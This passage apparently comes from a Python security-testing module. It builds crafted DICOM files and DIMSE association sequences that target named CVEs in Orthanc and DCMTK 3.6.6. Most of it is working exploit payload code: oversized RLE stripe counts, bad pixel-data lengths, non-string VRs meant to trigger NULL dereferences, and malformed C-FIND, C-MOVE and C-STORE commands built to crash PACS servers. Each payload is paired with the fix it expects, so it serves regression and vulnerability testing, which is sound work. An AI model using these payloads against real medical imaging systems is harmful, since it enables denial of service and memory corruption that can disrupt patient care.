            Element(0x0028, 0x0100, 'US', 16),
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            # Philips ELSCINT1 private block: (07A1,100A) holds the RLE stream
            # and (07A1,1011) names PMSCT_RLE1; (7FE0,0010) must be absent so
            # ImageSource::Setup enters else-if (DecodePsmctRle1).
            Element.raw(tag=0x07a10010, vr='LO', value=b'ELSCINT1'),
            Element.raw(tag=0x07a1100a, vr='OB', value=rle_escape),
            Element.raw(tag=0x07a11011, vr='CS', value=b'PMSCT_RLE1'),
        ]
        results.append(AttackResult(
            name='cve_2026_5441_01_pmsct_rle1_escape_markers',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='Philips PMSCT_RLE1 stream in (07a1,100a) without '
                        '(7fe0,0010) ending in a truncated 0xA5 escape marker '
                        'that reads past the buffer in DecodePsmctRle1',
            expected_behavior='DecodePsmctRle1 must check i + 2 < length before '
                              'reading escape operands from (07a1,100a)',
            metadata={'cve': 'CVE-2026-5441', 'product': 'Orthanc',
                      'cve_batch': 'CVE-2026-5437..5445', 'bug_class': 'oob-read',
                      'target_func': 'DicomImageDecoder::DecodePsmctRle1',
                      'target_field': '(07a1,100a) PMSCT_RLE1 data + (07a1,1011) PMSCT_RLE1'}
        ))

        return results

    # -------------------------------------------------------------------------
    # DCMTK 3.6.6 dcmnet / dcmdata / dcmimgle / dcmimage / dcmqrdb CVEs
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2021_41689_du_getstring_doelement() -> List[AttackResult]:
        """
        CVE-2021-41689 (and sibling CVE-2019-1010228): ``DU_getStringDOElement``
        in ``dcmnet/libsrc/diutil.cc:169`` (DCMTK <= 3.6.6).

        In DCMTK 3.6.6, ``DU_getStringDOElement`` declares an uninitialized
        ``char *aString;``, casts ``(DcmByteString *)stack.top()``, calls
        ``ec = elem->getString(aString);`` and immediately calls
        ``OFStandard::strlcpy(s, aString, bufsize);`` without checking ``ec``
        or initializing ``aString = NULL``. When ``(0008,0016)`` or
        ``(0008,0018)`` in a C-STORE dataset is encoded with a non-string VR
        (such as ``US`` under Explicit VR LE where ``dcmPreferVRFromDataDictionary``
        is ``OFFalse``), ``getString`` returns ``EC_IllegalCall`` and
        ``strlcpy`` dereferences uninitialized ``aString``. Overlong UID strings
        also exercise fixed ``DIC_UI`` stack buffers in callers.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        # Variant 1: (0008,0016) and (0008,0018) encoded with non-string VR US
        # and non-zero length so DU_getStringDOElement calls strlcpy on
        # uninitialized aString.
        nonstring_elems = [
            Element.raw(tag=0x00080016, vr=b'US', value=b'\x01\x02\x03\x04\x05\x06\x07\x08'),
            Element.raw(tag=0x00080018, vr=b'US', value=b'\x11\x12\x13\x14\x15\x16\x17\x18'),
            Element(0x0008, 0x0060, 'CS', 'OT'),
            Element(0x0010, 0x0010, 'PN', 'Doe^John'),
            Element(0x0010, 0x0020, 'LO', 'CVE202141689'),
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr=b'OW', value=b'\x00' * 16),
        ]
        results.append(AttackResult(
            name='cve_2021_41689_01_sop_uid_nonstring_vr_dataset',
            category='cve',
            payload=CVEAttacks._image_part10(
                CVEAttacks._ds_bytes(nonstring_elems), EXPLICIT_LE),
            description='SOP Class/Instance UID (0008,0016)/(0008,0018) encoded '
                        'with VR US in Explicit VR LE so DU_getStringDOElement '
                        'passes uninitialized aString to strlcpy',
            expected_behavior='DU_getStringDOElement must initialize aString and '
                              'check elem->getString(aString) before copying',
            metadata={'cve': 'CVE-2021-41689', 'related_cve': 'CVE-2019-1010228',
                      'product': 'DCMTK', 'delivery_hint': 'cstore',
                      'transfer_syntax': EXPLICIT_LE,
                      'bug_class': 'uninitialized-pointer-deref',
                      'target_func': 'DU_getStringDOElement / DU_findSOPClassAndInstanceInDataSet',
                      'target_field': '(0008,0016)/(0008,0018) non-string VR US'}
        ))

        # Variant 2: Overlong (512-byte) SOP Class and Instance UIDs in dataset
        # probing fixed 64-byte DIC_UI caller buffers.
        overlong_uid = ('1.2.840.10008.' + ('1.' * 250))[:512]
        overlong_elems = [
            Element.raw(tag=0x00080016, vr=b'UI', value=overlong_uid.encode('ascii')),
            Element.raw(tag=0x00080018, vr=b'UI', value=overlong_uid.encode('ascii')),
            Element(0x0008, 0x0060, 'CS', 'OT'),
            Element(0x0010, 0x0010, 'PN', 'Doe^John'),
            Element(0x0010, 0x0020, 'LO', 'CVE202141689'),
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr=b'OW', value=b'\x00' * 16),
        ]
        results.append(AttackResult(
            name='cve_2021_41689_02_overlong_sop_uid_dataset',
            category='cve',
            payload=CVEAttacks._image_part10(
                CVEAttacks._ds_bytes(overlong_elems), EXPLICIT_LE),
            description='512-byte SOP Class/Instance UIDs in C-STORE dataset '
                        'probing DU_getStringDOElement DIC_UI buffer bounds',
            expected_behavior='DU_getStringDOElement must bound-copy into DIC_UI',
            metadata={'cve': 'CVE-2021-41689', 'related_cve': 'CVE-2019-1010228',
                      'product': 'DCMTK', 'delivery_hint': 'cstore',
                      'transfer_syntax': EXPLICIT_LE,
                      'bug_class': 'buffer-overflow',
                      'target_func': 'DU_getStringDOElement',
                      'target_field': '(0008,0016)/(0008,0018) overlong UI'}
        ))

        return results

    @staticmethod
    def cve_2024_34508_34509_dimse_command_segfault() -> List[AttackResult]:
        """
        CVE-2024-34508 (dcmnet ``DIMSE_parseCmdObject`` / ``dimcmd.cc:getString``)
        and CVE-2024-34509 (dcmdata invalid DIMSE command-set segfault).

        Delivered as complete 3-step association sequences (A-ASSOCIATE-RQ ->
        command P-DATA-TF -> A-RELEASE-RQ) so the peer enters Sta6 and hands the
        command PDV to ``DIMSE_receiveCommand`` / ``DIMSE_parseCmdObject`` rather
        than aborting at Sta1 on an unassociated P-DATA-TF.
        """
        sop_class = SECONDARY_CAPTURE_SOP_CLASS_UID
        results = []

        # CVE-2024-34508: DIMSE command set containing a sequence/non-string
        # element or malformed string length on a command tag read by
        # dimcmd.cc:getString (where char *aString is uninitialized in 3.6.6).
        cmd_body_34508 = b''.join([
            CVEAttacks._dimse_ui(0x0000, 0x0002, sop_class),
            CVEAttacks._dimse_us(0x0000, 0x0100, 0x0001),  # C-STORE-RQ
            CVEAttacks._dimse_us(0x0000, 0x0110, 1),
            CVEAttacks._dimse_us(0x0000, 0x0700, 0x0002),
            CVEAttacks._dimse_us(0x0000, 0x0800, 0x0101),  # no dataset
            # Affected SOP Instance UID (0000,1000) containing an embedded
            # sequence delimiter / invalid structure inside the command set.
            struct.pack('<HHI', 0x0000, 0x1000, 8) + struct.pack('<HHI', 0xFFFE, 0xE0DD, 0),
            # Move Originator AE Title (0000,1030) with max 64-byte boundary.
            struct.pack('<HHI', 0x0000, 0x1030, 64) + (b'A' * 64),
        ])
        cmd_34508 = CVEAttacks._dimse_ul(0x0000, 0x0000, len(cmd_body_34508)) + cmd_body_34508
        steps_34508 = [
            CVEAttacks._associate_rq(sop_class, called_ae='STORESCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, cmd_34508),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2024_34508_01_dimse_cmd_parse_corrupt_elements',
            category='cve',
            payload=b''.join(steps_34508),
            description='Associated C-STORE-RQ command PDV with corrupted '
                        '(0000,1000)/(0000,1030) command elements targeting '
                        'DIMSE_parseCmdObject / dimcmd.cc:getString',
            expected_behavior='DIMSE_parseCmdObject must validate command-set '
                              'elements and check getString return values',
            metadata={'cve': 'CVE-2024-34508', 'related_cve': 'CVE-2024-34509',
                      'product': 'DCMTK', 'target_role': 'scp-server',
                      'steps': steps_34508,
                      'bug_class': 'invalid-dimse-command',
                      'target_func': 'DIMSE_parseCmdObject / dimcmd.cc:getString'}
        ))

        # CVE-2024-34509: Invalid DIMSE CommandField (0xDEAD) with malformed
        # command dataset delivered after A-ASSOCIATE-RQ in Sta6.
        cmd_body_34509 = b''.join([
            CVEAttacks._dimse_ui(0x0000, 0x0002, sop_class),
            CVEAttacks._dimse_us(0x0000, 0x0100, 0xDEAD),  # Invalid CommandField
            CVEAttacks._dimse_us(0x0000, 0x0110, 1),
            CVEAttacks._dimse_us(0x0000, 0x0800, 0x0000),  # claims dataset follows
        ])
        cmd_34509 = CVEAttacks._dimse_ul(0x0000, 0x0000, len(cmd_body_34509)) + cmd_body_34509
        steps_34509 = [
            CVEAttacks._associate_rq(sop_class, called_ae='STORESCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, cmd_34509),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2024_34509_01_associated_invalid_dimse_command',
            category='cve',
            payload=b''.join(steps_34509),
            description='Associated DIMSE command PDV with invalid CommandField '
                        '0xDEAD and missing dataset PDV in Sta6',
            expected_behavior='SCP must reject unknown CommandField 0xDEAD '
                              'cleanly without segfaulting in dcmdata/dcmnet',
            metadata={'cve': 'CVE-2024-34509', 'related_cve': 'CVE-2024-34508',
                      'product': 'DCMTK', 'target_role': 'scp-server',
                      'steps': steps_34509,
                      'bug_class': 'invalid-dimse-command',
                      'target_func': 'DIMSE_receiveCommand / DIMSE_parseCmdObject'}
        ))

        return results

    @staticmethod
    def cve_2025_9732_dcmtk_ybr_planar_oob() -> List[AttackResult]:
        """
        CVE-2025-9732: out-of-bounds read / memory corruption in DCMTK
        ``DiYBRPixelTemplate::convert`` (``dcmimage/include/dcmtk/dcmimage/diybrpxt.h:134``).

        In DCMTK 3.6.6, when ``PhotometricInterpretation`` is ``YBR_FULL``,
        ``SamplesPerPixel`` is 3, and ``PlanarConfiguration`` is 1, ``convert()``
        sets ``cb = y + planeSize`` and ``cr = cb + planeSize`` (where
        ``planeSize = Rows * Columns``) without checking that the input pixel
        buffer holds at least ``3 * planeSize`` samples. Supplying a 96-byte
        Pixel Data buffer for a 64×64 frame makes ``cb`` and ``cr`` read 4096
        and 8192 samples past the heap allocation.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        for idx, (bits, vr_name, label) in enumerate((
            (8, 'OB', 'u8_lut_branch'),
            (16, 'OW', 'u16_convert_branch'),
        ), 1):
            elems = [
                Element(0x0008, 0x0060, 'CS', 'OT'),
                Element(0x0028, 0x0002, 'US', 3),             # SamplesPerPixel = 3
                Element(0x0028, 0x0004, 'CS', 'YBR_FULL'),    # PhotometricInterpretation
                Element(0x0028, 0x0006, 'US', 1),             # PlanarConfiguration = 1
                Element(0x0028, 0x0010, 'US', 64),            # Rows = 64
                Element(0x0028, 0x0011, 'US', 64),            # Columns = 64 (planeSize=4096)
                Element(0x0028, 0x0100, 'US', bits),          # BitsAllocated
                Element(0x0028, 0x0101, 'US', bits),          # BitsStored
                Element(0x0028, 0x0102, 'US', bits - 1),      # HighBit
                Element(0x0028, 0x0103, 'US', 0),             # PixelRepresentation
                Element.raw(tag=0x7FE00010, vr=vr_name, value=b'\x40' * 96),
            ]
            results.append(AttackResult(
                name=f'cve_2025_9732_{idx:02d}_ybr_full_planar1_{label}',
                category='cve',
                payload=CVEAttacks._image_part10(
                    CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
                description=f'YBR_FULL PlanarConfiguration=1 ({bits}-bit) with '
                            '64×64 geometry (planeSize=4096) but only 96 bytes '
                            'of Pixel Data',
                expected_behavior='DiYBRPixelTemplate::convert must verify '
                                  'InputCount >= Count before advancing cb/cr '
                                  'by planeSize',
                metadata={'cve': 'CVE-2025-9732', 'product': 'DCMTK',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': EXPLICIT_LE,
                          'bug_class': 'oob-read',
                          'target_func': 'DiYBRPixelTemplate::convert (diybrpxt.h)',
                          'target_field': '(7FE0,0010) PixelData vs (0028,0004)=YBR_FULL + (0028,0006)=1'}
            ))

        return results

    @staticmethod
    def cve_2025_25474_dcmtk_diinpxt_bits_overflow() -> List[AttackResult]:
        """
        CVE-2025-25474: buffer overflow in DCMTK ``DiInputPixelTemplate::convert``
        (``dcmimgle/include/dcmtk/dcmimgle/diinpxt.h:500``).

        When ``BitsStored`` / ``HighBit`` disagree with ``BitsAllocated`` and the
        stored ``PixelData`` buffer is shorter than ``Rows * Columns``, the
        bit-unpacking and sign-extension loops in ``diinpxt.h`` index out of
        bounds on the ``mask[bitsof_T1]`` table or pixel buffer.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        for idx, (bits_alloc, bits_stored, high_bit, label) in enumerate((
            (8, 16, 15, 'bits_stored_exceeds_u8'),
            (12, 16, 15, 'unaligned_case4_mask_oob'),
        ), 1):
            elems = [
                Element(0x0008, 0x0060, 'CS', 'OT'),
                Element(0x0028, 0x0002, 'US', 1),
                Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
                Element(0x0028, 0x0010, 'US', 256),
                Element(0x0028, 0x0011, 'US', 256),
                Element(0x0028, 0x0100, 'US', bits_alloc),
                Element(0x0028, 0x0101, 'US', bits_stored),
                Element(0x0028, 0x0102, 'US', high_bit),
                Element(0x0028, 0x0103, 'US', 1),
                Element.raw(tag=0x7FE00010, vr='OW', value=b'\x80' * 32),
            ]
            results.append(AttackResult(
                name=f'cve_2025_25474_{idx:02d}_diinpxt_{label}',
                category='cve',
                payload=CVEAttacks._image_part10(
                    CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
                description=f'BitsAllocated={bits_alloc}, BitsStored={bits_stored}, '
                            f'HighBit={high_bit} on 256×256 image with 32-byte '
                            'PixelData',
                expected_behavior='DiInputPixelTemplate::convert must validate '
                                  'BitsStored <= BitsAllocated and bound-check '
                                  'input pixel length',
                metadata={'cve': 'CVE-2025-25474', 'product': 'DCMTK',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': EXPLICIT_LE,
                          'bug_class': 'buffer-overflow',
                          'target_func': 'DiInputPixelTemplate::convert (diinpxt.h)',
                          'target_field': '(0028,0100..0102) BitsAllocated/BitsStored/HighBit'}
            ))

        return results

    @staticmethod
    def cve_2025_25475_dcmtk_rle_bad_header() -> List[AttackResult]:
        """
        CVE-2025-25475: NULL pointer dereference / out-of-bounds fragment walk
        in DCMTK ``DcmRLECodecDecoder::decode`` (``dcmdata/libsrc/dcrleccd.cc``).

        In DCMTK 3.6.6, ``DcmRLECodecDecoder`` reads the 64-byte RLE header
        (``numberOfStripes`` + 15 stripe offsets) from the first pixel fragment
        and advances across fragments via ``pixSeq->getItem(pixItem, currentItem++)``
        when a stripe offset exceeds ``fragmentLength``. Malformed stripe counts
        and offsets that point past the available fragments trigger NULL/invalid
        fragment dereferences in the RLE codec.
        """
        RLE_LOSSLESS = '1.2.840.10008.1.2.5'
        results = []

        # Variant 1: RLE header declares 0xFFFFFFFF stripes.
        hdr_over = struct.pack('<I', 0xFFFFFFFF) + b'\x00' * 60
        epd1 = EncapsulatedPixelData(transfer_syntax=RLE_LOSSLESS)
        epd1.clear_offset_table()
        epd1.add_fragment(hdr_over)
        elems1 = [
            Element(0x0008, 0x0060, 'CS', 'OT'),
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 16),
            Element(0x0028, 0x0011, 'US', 16),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr='OB', value=epd1.encode(),
                        length=0xFFFFFFFF),
        ]
        results.append(AttackResult(
            name='cve_2025_25475_01_rle_header_overdeclared_stripes',
            category='cve',
            payload=CVEAttacks._image_part10(
                CVEAttacks._ds_bytes(elems1), RLE_LOSSLESS),
            description='Encapsulated RLE Lossless header declares 0xFFFFFFFF '
                        'stripes in a 64-byte fragment',
            expected_behavior='DcmRLECodecDecoder must reject invalid stripe '
                              'counts and null-check fragments',
            metadata={'cve': 'CVE-2025-25475', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': RLE_LOSSLESS,
                      'bug_class': 'null-deref',
                      'target_func': 'DcmRLECodecDecoder::decode (dcrleccd.cc)',
                      'target_field': '(7FE0,0010) RLE header numberOfStripes'}
        ))

        # Variant 2: numberOfStripes == 3 (matches SamplesPerPixel=3 *
        # BytesAllocated=1 at dcrleccd.cc:200), but stripe offsets point past the
        # single 68-byte fragment so the fragment-walk loop at dcrleccd.cc:242
        # advances past the end of pixSeq.
        hdr_offsets = struct.pack('<IIII', 3, 64, 4096, 8192) + b'\x00' * 48 + b'\x00\x41\x00\x42'
        epd2 = EncapsulatedPixelData(transfer_syntax=RLE_LOSSLESS)
        epd2.clear_offset_table()
        epd2.add_fragment(hdr_offsets)
        elems2 = [
            Element(0x0008, 0x0060, 'CS', 'OT'),
            Element(0x0028, 0x0002, 'US', 3),
            Element(0x0028, 0x0004, 'CS', 'RGB'),
            Element(0x0028, 0x0006, 'US', 0),
            Element(0x0028, 0x0010, 'US', 16),
            Element(0x0028, 0x0011, 'US', 16),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr='OB', value=epd2.encode(),
                        length=0xFFFFFFFF),
        ]
        results.append(AttackResult(
            name='cve_2025_25475_02_rle_stripe_offset_past_fragment',
            category='cve',
            payload=CVEAttacks._image_part10(
                CVEAttacks._ds_bytes(elems2), RLE_LOSSLESS),
            description='RLE Lossless with valid numberOfStripes=3 (RGB 8-bit) '
                        'whose stripe offsets (4096, 8192) exceed the single '
                        '68-byte fragment',
            expected_behavior='DcmRLECodecDecoder must bound-check stripe '
                              'offsets against available fragments',
            metadata={'cve': 'CVE-2025-25475', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': RLE_LOSSLESS,
                      'bug_class': 'null-deref',
                      'target_func': 'DcmRLECodecDecoder::decode (dcrleccd.cc)',
                      'target_field': '(7FE0,0010) RLE stripe offset table'}
        ))

        return results

    @staticmethod
    def cve_2025_2357_dcmtk_jpegls_corrupt_stream() -> List[AttackResult]:
        """
        CVE-2025-2357: memory corruption in DCMTK ``dcmjpls`` (bundled CharLS
        JPEG-LS decoder in DCMTK 3.6.6) when decoding a malformed JPEG-LS
        codestream.
        """
        JPEGLS_LOSSLESS = '1.2.840.10008.1.2.4.80'
        results = []

        # Variant 1: SOI + JPEG-LS SOF55 (0xFFF7) with truncated parameters.
        stream1 = bytes.fromhex('FFD8FFF7000B08') + b'\x00' * 6
        # Variant 2: SOI + SOF55 declaring 65535x65535 16-bit 3-component frame
        # against a 16x16 8-bit 1-component DICOM header + LSE (0xFFF8) + SOS.
        stream2 = (
            b'\xFF\xD8'
            + b'\xFF\xF7\x00\x11\x10\xFF\xFF\xFF\xFF\x03\x01\x11\x00\x02\x11\x00\x03\x11\x00'
            + b'\xFF\xF8\x00\x0D\x01\xFF\xFF\x00\x01\x00\x02\x00\x03\x00\x40'
            + b'\xFF\xDA\x00\x08\x01\x01\x00\x00\x00\x00\xFF\xD9'
        )

        for idx, (stream, label, desc) in enumerate((
            (stream1, 'truncated_sof55',
             'JPEG-LS codestream truncated mid-SOF55 marker (0xFFF7)'),
            (stream2, 'oversized_sof55_lse',
             'JPEG-LS SOF55 declares 65535×65535×3 16-bit frame vs 16×16×1 '
             '8-bit DICOM header'),
        ), 1):
            epd = EncapsulatedPixelData(transfer_syntax=JPEGLS_LOSSLESS)
            epd.clear_offset_table()
            epd.add_fragment(stream)
            elems = [
                Element(0x0008, 0x0060, 'CS', 'OT'),
                Element(0x0028, 0x0002, 'US', 1),
                Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
                Element(0x0028, 0x0010, 'US', 16),
                Element(0x0028, 0x0011, 'US', 16),
                Element(0x0028, 0x0100, 'US', 8),
                Element(0x0028, 0x0101, 'US', 8),
                Element(0x0028, 0x0102, 'US', 7),
                Element(0x0028, 0x0103, 'US', 0),
                Element.raw(tag=0x7FE00010, vr='OB', value=epd.encode(),
                            length=0xFFFFFFFF),
            ]
            results.append(AttackResult(
                name=f'cve_2025_2357_{idx:02d}_jpegls_{label}',
                category='cve',
                payload=CVEAttacks._image_part10(
                    CVEAttacks._ds_bytes(elems), JPEGLS_LOSSLESS),
                description=desc,
                expected_behavior='dcmjpls must validate SOF55/LSE marker lengths '
                                  'and reconcile dimensions with the DICOM header',
                metadata={'cve': 'CVE-2025-2357', 'product': 'DCMTK',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': JPEGLS_LOSSLESS,
                          'bug_class': 'memory-corruption',
                          'target_func': 'DJLSDecompress / CharLS (dcmjpls)',
                          'target_field': '(7FE0,0010) JPEG-LS codestream'}
            ))

        return results

    @staticmethod
    def cve_2025_14841_dcmtk_qr_find_move_null_string() -> List[AttackResult]:
        """
        CVE-2025-14841: NULL pointer dereference / memory corruption in DCMTK
        ``DcmQueryRetrieveIndexDatabaseHandle::startFindRequest``
        (``dcmqrdb/libsrc/dcmqrdbi.cc:1365``) and ``startMoveRequest``
        (``dcmqrdbi.cc:2047``).

        In DCMTK 3.6.6, both functions iterate over the request identifier
        elements and execute::

            char *s = NULL;
            dcelem->getString(s);
            OFStandard::strlcpy(elem.PValueField, s, elem.ValueLength+1);

        When Explicit VR Little Endian is negotiated and ``(0008,0052)``
        ``QueryRetrieveLevel`` or any ``DB_TagSupported`` identifier tag (such
        as ``(0020,000D)`` ``StudyInstanceUID``) is sent with a non-string VR
        (e.g. ``US``) and non-zero length, ``getString(s)`` fails and leaves
        ``s == NULL``, causing ``strlcpy`` to dereference ``NULL``.
        """
        STUDY_ROOT_FIND = '1.2.840.10008.5.1.4.1.2.2.1'
        STUDY_ROOT_MOVE = '1.2.840.10008.5.1.4.1.2.2.2'
        EXPLICIT_LE = EXPLICIT_VR_LITTLE_ENDIAN_UID
        results = []

        # Variant 1: Study Root C-FIND-RQ with (0008,0052) and (0020,000D)
        # encoded as VR US under Explicit VR LE -> startFindRequest NULL deref.
        find_ident = CVEAttacks._ds_bytes([
            Element.raw(tag=0x00080052, vr=b'US', value=b'ST'),
            Element(0x0010, 0x0010, 'PN', '*'),
            Element.raw(tag=0x0020000D, vr=b'US', value=b'1234'),
        ])
        find_steps = [
            CVEAttacks._associate_rq(STUDY_ROOT_FIND, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1,
                                     transfer_syntax_uid=EXPLICIT_LE),
            CVEAttacks._pdata(1, CVEAttacks._c_find_rq_command(STUDY_ROOT_FIND, 1),
                              find_ident),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2025_14841_01_cfind_nonstring_qr_level',
            category='cve',
            payload=b''.join(find_steps),
            description='Study Root C-FIND-RQ in Explicit VR LE encoding '
                        'QueryRetrieveLevel (0008,0052) and StudyInstanceUID '
                        '(0020,000D) with VR US so startFindRequest calls '
                        'strlcpy(PValueField, NULL, ...)',
            expected_behavior='startFindRequest must check dcelem->getString(s) '
                              'and s != NULL before calling strlcpy',
            metadata={'cve': 'CVE-2025-14841', 'product': 'DCMTK',
                      'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'Study Root C-FIND',
                      'steps': find_steps,
                      'bug_class': 'null-deref',
                      'target_func': 'DcmQueryRetrieveIndexDatabaseHandle::startFindRequest',
                      'target_field': '(0008,0052)/(0020,000D) VR US in C-FIND identifier'}
        ))

        # Variant 2: Study Root C-MOVE-RQ with valid (0008,0052) CS='STUDY' and
        # (0020,000D) StudyInstanceUID encoded as VR US -> startMoveRequest
        # NULL deref at dcmqrdbi.cc:2049.
        move_ident = CVEAttacks._ds_bytes([
            Element(0x0008, 0x0052, 'CS', 'STUDY'),
            Element.raw(tag=0x0020000D, vr=b'US', value=b'1234'),
        ])
        move_steps = [
            CVEAttacks._associate_rq(STUDY_ROOT_MOVE, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1,
                                     transfer_syntax_uid=EXPLICIT_LE),
            CVEAttacks._pdata(1, CVEAttacks._c_move_rq_command(STUDY_ROOT_MOVE, 'C_SCARE', 2),
                              move_ident),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2025_14841_02_cmove_nonstring_qr_identifier',
            category='cve',
            payload=b''.join(move_steps),
            description='Study Root C-MOVE-RQ in Explicit VR LE encoding '
                        'StudyInstanceUID (0020,000D) with VR US so '
                        'startMoveRequest calls strlcpy(PValueField, NULL, ...)',
            expected_behavior='startMoveRequest must check dcelem->getString(s) '
                              'and s != NULL before calling strlcpy',
            metadata={'cve': 'CVE-2025-14841', 'product': 'DCMTK',
                      'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'Study Root C-MOVE',
                      'steps': move_steps,
                      'bug_class': 'null-deref',
                      'target_func': 'DcmQueryRetrieveIndexDatabaseHandle::startMoveRequest',
                      'target_field': '(0020,000D) StudyInstanceUID VR US in C-MOVE identifier'}
        ))

        return results

    @staticmethod
    def cve_2021_41687_41688_41690_dcmtk_qr_free_dos() -> List[AttackResult]:
        """
        CVE-2021-41687, CVE-2021-41688, and CVE-2021-41690: improper pointer/list
        cleanup and memory-free flaws in DCMTK ``dcmqrdb`` C-FIND and C-MOVE
        request handling (``dcmqrdb/libsrc/dcmqrdbi.cc`` in DCMTK 3.6.6).

        In DCMTK 3.6.6:
          * ``startFindRequest`` (lines 1399-1405) returns on an illegal
            ``(0008,0052) QueryRetrieveLevel`` without freeing already-appended
            nodes in ``handle_->findRequestList``;
          * ``startMoveRequest`` (lines 2069-2075) returns on an illegal
            ``QueryRetrieveLevel`` without freeing either ``elem.PValueField``
            or ``handle_->findRequestList``;
          * Hierarchical key validation failure in ``testFindRequestList`` /
            ``testMoveRequestList`` across back-to-back queries exercises
            ``DB_FreeElementList`` cleanup paths on the same association.
        """
        STUDY_ROOT_FIND = '1.2.840.10008.5.1.4.1.2.2.1'
        STUDY_ROOT_MOVE = '1.2.840.10008.5.1.4.1.2.2.2'
        results = []

        # CVE-2021-41687: C-FIND identifier with supported tags followed by an
        # illegal QueryRetrieveLevel and a second C-FIND on the same association.
        ident_41687 = (
            Element(0x0008, 0x0050, 'SH', 'ACC001').encode(implicit_vr=True)
            + Element(0x0010, 0x0010, 'PN', 'Doe^John').encode(implicit_vr=True)
            + Element(0x0010, 0x0020, 'LO', 'PAT001').encode(implicit_vr=True)
            + Element(0x0008, 0x0052, 'CS', 'INVALID_QR_LEVEL').encode(implicit_vr=True)
            + Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.41687').encode(implicit_vr=True)
        )
        steps_41687 = [
            CVEAttacks._associate_rq(STUDY_ROOT_FIND, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, CVEAttacks._c_find_rq_command(STUDY_ROOT_FIND, 1),
                              ident_41687),
            CVEAttacks._pdata(1, CVEAttacks._c_find_rq_command(STUDY_ROOT_FIND, 2),
                              ident_41687),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2021_41687_01_cfind_illegal_qr_level_after_keys',
            category='cve',
            payload=b''.join(steps_41687),
            description='Back-to-back Study Root C-FIND-RQs placing supported '
                        'keys ahead of an illegal QueryRetrieveLevel (0008,0052)',
            expected_behavior='startFindRequest must free findRequestList and '
                              'PValueField on every error path',
            metadata={'cve': 'CVE-2021-41687',
                      'related_cve': 'CVE-2021-41688, CVE-2021-41690',
                      'product': 'DCMTK', 'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'Study Root C-FIND',
                      'steps': steps_41687,
                      'bug_class': 'improper-free-or-leak',
                      'target_func': 'DcmQueryRetrieveIndexDatabaseHandle::startFindRequest'}
        ))

        # CVE-2021-41688: C-MOVE identifier with supported keys followed by an
        # illegal QueryRetrieveLevel where startMoveRequest returns without
        # freeing elem.PValueField or handle_->findRequestList.
        ident_41688 = (
            Element(0x0010, 0x0020, 'LO', 'PAT002').encode(implicit_vr=True)
            + Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.41688').encode(implicit_vr=True)
            + Element(0x0008, 0x0052, 'CS', 'BAD_MOVE_LEVEL').encode(implicit_vr=True)
        )
        steps_41688 = [
            CVEAttacks._associate_rq(STUDY_ROOT_MOVE, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, CVEAttacks._c_move_rq_command(STUDY_ROOT_MOVE, 'C_SCARE', 1),
                              ident_41688),
            CVEAttacks._pdata(1, CVEAttacks._c_move_rq_command(STUDY_ROOT_MOVE, 'C_SCARE', 2),
                              ident_41688),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2021_41688_01_cmove_illegal_qr_level_cleanup',
            category='cve',
            payload=b''.join(steps_41688),
